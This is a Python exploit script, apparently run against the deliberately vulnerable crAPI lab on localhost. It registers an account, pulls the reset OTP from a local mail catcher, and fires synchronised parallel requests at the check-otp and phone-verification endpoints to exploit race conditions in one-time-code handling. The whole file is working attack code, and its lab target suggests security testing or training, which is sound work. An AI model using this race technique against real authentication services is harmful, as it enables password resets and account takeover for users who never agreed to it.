import json, re, time, random, threading, quopri, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
MAIL = "http://127.0.0.1:8025"
def req(path, method="GET", body=None, token=None, base=BASE, timeout=15):
    h = {"Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    data = None
    if body is not None: data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
email = f"raceotp{random.randint(100000,999999)}@teste.com"; number = str(11990000000 + random.randint(1000, 9999))
print("signup:", req("/identity/api/auth/signup", "POST", {"name": "raceotp", "email": email, "number": number, "password": "!123Qwerty"})[0])
print("forget:", req("/identity/api/auth/forget-password", "POST", {"email": email})[0]); time.sleep(1)
s, b = req("/api/v2/messages", base=MAIL); otp = None
for m in json.loads(b).get("items", []):
    if m["Content"]["Headers"].get("To", [""])[0] == email and m["Content"]["Headers"].get("Subject", [""])[0] == "crAPI OTP":
        mm = re.search(r"otp is:\s*(\d{4})", m["Content"].get("Body", ""))
        if mm: otp = mm.group(1)
        if otp: break
pws = [f"RacePw{i}!2026" for i in range(5)]
barrier = threading.Barrier(5); results = []
def worker(i):
    barrier.wait(); results.append(req("/identity/api/auth/v3/check-otp", "POST", {"email": email, "otp": otp, "password": pws[i]}))
threads = [threading.Thread(target=worker, args=(i,)) for i in range(5)]
for t in threads: t.start()
for t in threads: t.join()
print("v3 check-otp race:", sorted(str(x[0]) for x in results))
working = None
for i, pw in enumerate(pws):
    s, b = req("/identity/api/auth/login", "POST", {"email": email, "password": pw})
    print("login pw", i, "->", s)
    if s == 200: working = (pw, json.loads(b)["token"])
if working:
    pw, tok = working
    num = json.loads(req("/identity/api/v2/user/dashboard", token=tok)[1])["number"]; new = str(11990000000 + random.randint(1000, 9999))
    print("change-phone:", req("/identity/api/v2/user/change-phone-number", "POST", {"old_number": num, "new_number": new}, tok)[0]); time.sleep(1)
    s, b = req("/api/v2/messages", base=MAIL); potp = None
    for m in json.loads(b).get("items", []):
        if m["Content"]["Headers"].get("To", [""])[0] == email and "Change Phone Number OTP" in m["Content"]["Headers"].get("Subject", [""])[0]:
            dec = quopri.decodestring(m["Content"].get("Body", "").encode()).decode(errors="replace")
            mm = re.search(r"otp:\s*(?:<b>)?(\d{4})", dec)
            if mm: potp = mm.group(1)
            if potp: break
    barrier2 = threading.Barrier(5); results2 = []
    def worker2(i):
        barrier2.wait(); results2.append(req("/identity/api/v2/user/verify-phone-otp", "POST", {"old_number": num, "new_number": new, "otp": potp}, tok))
    threads2 = [threading.Thread(target=worker2, args=(i,)) for i in range(5)]
    for t in threads2: t.start()
    for t in threads2: t.join()
    print("verify-phone-otp race:", sorted(str(x[0]) for x in results2))
